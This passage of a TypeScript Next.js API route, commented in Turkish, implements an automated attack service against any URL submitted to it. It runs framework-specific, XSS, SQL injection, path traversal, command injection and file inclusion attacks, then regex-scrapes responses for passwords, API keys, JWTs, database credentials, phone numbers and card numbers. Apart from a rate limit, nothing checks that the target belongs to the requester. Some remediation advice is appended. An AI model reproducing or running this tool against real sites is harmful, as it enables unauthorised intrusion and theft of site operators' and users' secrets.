  // Sadece JSON response'larda veya config dosyalarında olan email'leri ekle
  if (html.includes('"email"') || html.includes('"mail"') || html.includes('DB_USER') || html.includes('SMTP')) {
    sensitiveData.push(...emails.map(e => `📧 Email: ${e}`))
  }
  
  // Şifreler (pattern'ler) - gerçek şifreler
  const passwordPatterns = [
    /password["']?\s*[:=]\s*["']([^"']{6,})["']/gi,
    /pass["']?\s*[:=]\s*["']([^"']{6,})["']/gi,
    /pwd["']?\s*[:=]\s*["']([^"']{6,})["']/gi,
    /"password"\s*:\s*"([^"]{6,})"/gi,
    /DB_PASSWORD\s*=\s*["']([^"']+)["']/gi,
    /PASSWORD\s*=\s*["']([^"']+)["']/gi,
  ]
  
  for (const pattern of passwordPatterns) {
    const matches = html.matchAll(pattern)
    for (const match of matches) {
      if (match[1] && match[1].length > 6 && !match[1].includes('http')) {
        sensitiveData.push(`🔐 Şifre bulundu: ${match[1].substring(0, 20)}*** (${match[1].length} karakter)`)
      }
    }
  }
  
  // API Key'ler
  const apiKeyPatterns = [
    /(api[_-]?key|apikey|secret[_-]?key|API_KEY|SECRET_KEY)["']?\s*[:=]\s*["']([a-zA-Z0-9_-]{20,})["']/gi,
    /(sk_live_|sk_test_|pk_live_|pk_test_)[a-zA-Z0-9_-]{20,}/gi,
  ]
  
  for (const pattern of apiKeyPatterns) {
    const matches = html.matchAll(pattern)
    for (const match of matches) {
      const key = match[2] || match[0]
      if (key && key.length > 20) {
        sensitiveData.push(`🔑 API Key/Secret: ${key.substring(0, 30)}... (${key.length} karakter)`)
      }
    }
  }
  
  // Token'lar
  const tokenPatterns = [
    /(token|access_token|bearer_token|auth_token)["']?\s*[:=]\s*["']([a-zA-Z0-9_-]{20,})["']/gi,
    /eyJ[a-zA-Z0-9_-]+\.[a-zA-Z0-9_-]+\.[a-zA-Z0-9_-]+/g, // JWT tokens
  ]
  
  for (const pattern of tokenPatterns) {
    const matches = html.matchAll(pattern)
    for (const match of matches) {
      const token = match[2] || match[0]
      if (token && token.length > 20) {
        sensitiveData.push(`🎫 Token: ${token.substring(0, 40)}... (${token.length} karakter)`)
      }
    }
  }
  
  // Veritabanı bilgileri
  if (html.includes('DB_PASSWORD') || html.includes('DB_USER') || html.includes('DB_NAME')) {
    const dbInfo = html.match(/(DB_(PASSWORD|USER|NAME|HOST))\s*=\s*["']([^"']+)["']/gi) || []
    sensitiveData.push(...dbInfo.map(info => `🗄️ ${info}`))
  }
  
  // Kullanıcı adları ve bilgileri
  const userPatterns = [
    /"username"\s*:\s*"([^"]+)"/gi,
    /"user"\s*:\s*"([^"]+)"/gi,
    /"name"\s*:\s*"([^"]+)"/gi,
  ]
  
  for (const pattern of userPatterns) {
    const matches = html.matchAll(pattern)
    for (const match of matches) {
      if (match[1] && match[1].length > 2) {
        sensitiveData.push(`👤 Kullanıcı: ${match[1]}`)
      }
    }
  }
  
  // Kredi kartı numaraları (pattern)
  const creditCards = html.match(/\b\d{4}[-\s]?\d{4}[-\s]?\d{4}[-\s]?\d{4}\b/g) || []
  if (creditCards.length > 0) {
    sensitiveData.push(`💳 Kredi Kartı Numaraları bulundu: ${creditCards.length} adet`)
  }
  
  // Telefon numaraları
  const phones = html.match(/(\+90|0)?\s?[5][0-9]{2}\s?[0-9]{3}\s?[0-9]{2}\s?[0-9]{2}/g) || []
  sensitiveData.push(...phones.map(p => `📱 Telefon: ${p}`))
  
  return [...new Set(sensitiveData)]
}

async function performPenetrationTest(url: string): Promise<PenetrationReport> {
  const attacks: AttackResult[] = []
  const dataExtracted: string[] = []
  const vulnerabilities: string[] = []
  const recommendations: string[] = []
  
  const securityLayers: Record<string, { passed: number; blocked: number }> = {}

  // Önce framework'ü tespit et
  const frameworkInfo = await detectFramework(url)
  console.log(`Framework tespit edildi: ${frameworkInfo.framework}`)

  // Framework'e özel saldırılar
  const frameworkAttacks = await performFrameworkSpecificAttacks(url, frameworkInfo.framework, frameworkInfo.technologies)
  attacks.push(...frameworkAttacks)
  
  // Framework saldırılarından veri çıkar
  for (const attack of frameworkAttacks) {
    if (attack.status === 'success' && attack.dataExtracted) {
      dataExtracted.push(attack.dataExtracted)
      if (!vulnerabilities.includes(frameworkInfo.framework)) {
        vulnerabilities.push(`${frameworkInfo.framework} Specific Vulnerability`)
      }
      
      // Response'dan hassas verileri çıkar
      if (attack.response) {
        const sensitiveData = await extractSensitiveData(attack.response, url)
        dataExtracted.push(...sensitiveData)
      }
    }
  }

  // Ana sayfadan hassas verileri çıkar
  try {
    const mainResponse = await fetch(url)
    const mainHtml = await mainResponse.text()
    const mainSensitiveData = await extractSensitiveData(mainHtml, url)
    dataExtracted.push(...mainSensitiveData)
  } catch {}

  // XSS saldırıları
  for (const payload of ATTACK_PAYLOADS.xss.slice(0, 3)) {
    const result = await performAttack(url, 'XSS (Cross-Site Scripting)', payload, 'URL Parameter')
    attacks.push(result)
    // Sadece gerçek saldırı başarılı olduğunda ve anlamlı veri çıkarıldığında ekle
    if (result.status === 'success' && result.dataExtracted && !result.dataExtracted.match(/@.*\.(com|net|org|edu)/i)) {
      dataExtracted.push(result.dataExtracted)
      if (!vulnerabilities.includes('XSS')) vulnerabilities.push('XSS')
    }
    if (result.securityLayer) {
      if (!securityLayers[result.securityLayer]) {
        securityLayers[result.securityLayer] = { passed: 0, blocked: 0 }
      }
      if (result.bypassed) {
        securityLayers[result.securityLayer].passed++
      } else {
        securityLayers[result.securityLayer].blocked++
      }
    }
    await new Promise(resolve => setTimeout(resolve, 500)) // Rate limiting
  }

  // SQL Injection saldırıları - Tüm payload'ları test et
  for (const payload of ATTACK_PAYLOADS.sqlInjection) {
    const result = await performAttack(url, 'SQL Injection', payload, 'Database Query')
    attacks.push(result)
    // Sadece gerçek SQL hatası veya veri çıkarıldığında ekle
    if (result.status === 'success' && result.dataExtracted && 
        (result.dataExtracted.includes('SQL') || result.dataExtracted.includes('database') || 
         result.dataExtracted.includes('error') || result.dataExtracted.includes('Veritabanı') ||
         result.dataExtracted.includes('injection') || result.dataExtracted.length > 100)) {
      dataExtracted.push(result.dataExtracted)
      if (!vulnerabilities.includes('SQL Injection')) vulnerabilities.push('SQL Injection')
    }
    await new Promise(resolve => setTimeout(resolve, 300)) // Rate limiting
  }

  // Path Traversal saldırıları
  for (const payload of ATTACK_PAYLOADS.pathTraversal.slice(0, 2)) {
    const result = await performAttack(url, 'Path Traversal', payload, 'File System')
    attacks.push(result)
    // Sadece gerçek dosya içeriği çıkarıldığında ekle
    if (result.status === 'success' && result.dataExtracted && 
        (result.dataExtracted.includes('root:') || result.dataExtracted.includes('bin/bash') || 
         result.dataExtracted.includes('<?php') || result.dataExtracted.length > 200)) {
      dataExtracted.push(result.dataExtracted)
      if (!vulnerabilities.includes('Path Traversal')) vulnerabilities.push('Path Traversal')
    }
    await new Promise(resolve => setTimeout(resolve, 500))
  }

  // Command Injection saldırıları - Tüm payload'ları test et
  for (const payload of ATTACK_PAYLOADS.commandInjection) {
    const result = await performAttack(url, 'Command Injection', payload, 'System Command')
    attacks.push(result)
    // Sadece gerçek komut çıktısı varsa ekle
    if (result.status === 'success' && result.dataExtracted && 
        (result.dataExtracted.includes('uid=') || result.dataExtracted.includes('gid=') || 
         result.dataExtracted.includes('whoami') || result.dataExtracted.includes('Komut') ||
         result.dataExtracted.includes('Command Injection') || result.dataExtracted.includes('Başarılı') ||
         result.dataExtracted.includes('Kullanıcı') || result.dataExtracted.includes('Sistem'))) {
      dataExtracted.push(result.dataExtracted)
      if (!vulnerabilities.includes('Command Injection')) vulnerabilities.push('Command Injection')
    }
    await new Promise(resolve => setTimeout(resolve, 300)) // Rate limiting
  }

  // LFI saldırıları
  for (const payload of ATTACK_PAYLOADS.lfi.slice(0, 2)) {
    const result = await performAttack(url, 'Local File Inclusion (LFI)', payload, 'File System')
    attacks.push(result)
    // Sadece gerçek dosya içeriği çıkarıldığında ekle
    if (result.status === 'success' && result.dataExtracted && 
        (result.dataExtracted.includes('root:') || result.dataExtracted.includes('bin/bash') || 
         result.dataExtracted.includes('<?php') || result.dataExtracted.length > 200)) {
      dataExtracted.push(result.dataExtracted)
      if (!vulnerabilities.includes('LFI')) vulnerabilities.push('LFI')
    }
    await new Promise(resolve => setTimeout(resolve, 500))
  }

    // İstatistikleri hesapla
  // Tüm hassas verileri dahil et (email, şifre, API key, token, vb.)
  const realDataExtracted = dataExtracted.filter(data => {
    // Çok kısa verileri filtrele
    if (data.length < 10) {
      return false
    }
    // Gerçek hassas verileri dahil et
    if (data.includes('Email:') || data.includes('Şifre') || data.includes('password') ||
        data.includes('API Key') || data.includes('Token') || data.includes('token') ||
        data.includes('XSS payload') || data.includes('SQL') || data.includes('Komut') || 
        data.includes('root:') || data.includes('bin/bash') || data.includes('<?php') ||
        data.includes('error') || data.includes('database') || data.includes('DB_') ||
        data.includes('Kullanıcı') || data.includes('Telefon') || data.includes('Kredi Kartı') ||
        data.length > 50) {
      return true
    }
    return false
  })

  const stats: PenetrationStats = {
    totalAttacks: attacks.length,
    successful: attacks.filter(a => a.status === 'success').length,
    failed: attacks.filter(a => a.status === 'failed').length,
    blocked: attacks.filter(a => a.status === 'blocked').length,
    criticalFound: attacks.filter(a => a.status === 'success' && a.severity === 'critical').length,
    dataExtracted: [...new Set(realDataExtracted)], // Sadece gerçek hassas veriler
    securityLayers: Object.entries(securityLayers).map(([layer, counts]) => ({
      layer,
      status: counts.passed > counts.blocked ? 'passed' : 'blocked',
      attacks: counts.passed + counts.blocked,
    })),
  }

  // Framework'e özel öneriler
  if (frameworkInfo.framework === 'WordPress') {
    if (vulnerabilities.some(v => v.includes('WordPress'))) {
      recommendations.push('WordPress wp-config.php dosyasını web root dışına taşıyın')
      recommendations.push('WordPress REST API user enumeration\'ı kapatın: add_filter(\'rest_endpoints\', function($endpoints) { if (isset($endpoints[\'/wp/v2/users\'])) { unset($endpoints[\'/wp/v2/users\']); } return $endpoints; });')
      recommendations.push('XML-RPC\'yi devre dışı bırakın: add_filter(\'xmlrpc_enabled\', \'__return_false\');')
      recommendations.push('wp-admin ve wp-login.php\'ye IP whitelist ekleyin')
    }
  }
  
  if (frameworkInfo.framework === 'React' || frameworkInfo.framework === 'Next.js') {
    if (vulnerabilities.some(v => v.includes('React') || v.includes('Next.js'))) {
      recommendations.push('.env dosyalarını public klasörüne koymayın, sadece server-side\'da kullanın')
      recommendations.push('Next.js\'de API route\'larında authentication ve rate limiting ekleyin')
      recommendations.push('Environment variable\'ları client-side\'a expose etmeyin (NEXT_PUBLIC_ prefix\'i olmayanlar)')
      recommendations.push('Source map\'leri production build\'de kaldırın')
    }
  }

  // Genel öneriler
  if (vulnerabilities.includes('XSS')) {
    recommendations.push('Content-Security-Policy header\'ı ekleyin: Content-Security-Policy: default-src \'self\'; script-src \'self\'')
    recommendations.push('Input validation ve output encoding yapın, XSS payload\'larını filtreleyin')
  }
  if (vulnerabilities.includes('SQL Injection')) {
    recommendations.push('Prepared statements kullanın: $stmt = $pdo->prepare("SELECT * FROM users WHERE id = ?"); $stmt->execute([$id]);')
    recommendations.push('Input sanitization yapın ve SQL injection karakterlerini filtreleyin')
  }
  if (vulnerabilities.includes('Path Traversal')) {
    recommendations.push('File path validation yapın ve whitelist kullanın')
    recommendations.push('Kullanıcı girdilerini direkt dosya yolu olarak kullanmayın')
  }
  if (vulnerabilities.includes('Command Injection')) {
    recommendations.push('System command execution\'ı kısıtlayın veya tamamen kaldırın')
    recommendations.push('Eğer gerekliyse, sadece whitelist\'teki komutlara izin verin')
  }
  
  // Hassas veri bulunduysa öneriler
  if (dataExtracted.some(d => d.includes('Şifre') || d.includes('password'))) {
    recommendations.push('Şifreleri asla kodda hardcode etmeyin, environment variable veya secure vault kullanın')
  }
  if (dataExtracted.some(d => d.includes('API Key') || d.includes('Token'))) {
    recommendations.push('API key ve token\'ları client-side\'a expose etmeyin, backend\'de saklayın')
  }
  if (dataExtracted.some(d => d.includes('Email'))) {
    recommendations.push('Email adreslerini JavaScript ile encode edin veya contact form kullanın')
  }
  
  if (stats.blocked === 0 && stats.successful > 0) {
    recommendations.push('WAF (Web Application Firewall) kurun (Cloudflare, AWS WAF, vb.)')
    recommendations.push('Rate limiting ekleyin ve şüpheli istekleri engelleyin')
  }

  return {
    url,
    framework: frameworkInfo.framework,
    frameworkVersion: frameworkInfo.version,
    attacks,
    stats,
    vulnerabilities,
    recommendations,
  }
}

export async function POST(request: NextRequest) {
  try {
    // Rate limiting kontrolü - Penetration testleri daha az sıklıkla yapılmalı
    const ip = request.ip || request.headers.get('x-forwarded-for') || 'unknown'
    if (!checkRateLimit(`penetration:${ip}`, 5, 300000)) { // 5 dakikada maksimum 5 istek
      return NextResponse.json(
        { error: 'Too many requests. Please try again later. Penetration tests are resource-intensive.' },
        { status: 429 }
      )
    }

    const body = await request.json()
    const { url } = body

    if (!url) {
      return NextResponse.json(
        { error: 'URL gerekli' },
        { status: 400 }
      )
    }

    // URL validation (ancak penetration test için localhost'a izin ver)
    let validatedUrl = url
    try {
      const urlObj = new URL(url.startsWith('http') ? url : `https://${url}`)
      if (!['http:', 'https:'].includes(urlObj.protocol)) {
        return NextResponse.json(
          { error: 'Invalid protocol. Only HTTP and HTTPS are allowed.' },
          { status: 400 }
        )
      }
      validatedUrl = urlObj.toString()
    } catch {
      return NextResponse.json(
        { error: 'Invalid URL format' },
        { status: 400 }
      )
    }

    const report = await performPenetrationTest(validatedUrl)

    return NextResponse.json(report)
  } catch (error) {
    console.error('Penetration test error:', error)
    return NextResponse.json(
      { error: 'Penetration test sırasında bir hata oluştu' },
      { status: 500 }
    )
  }
}

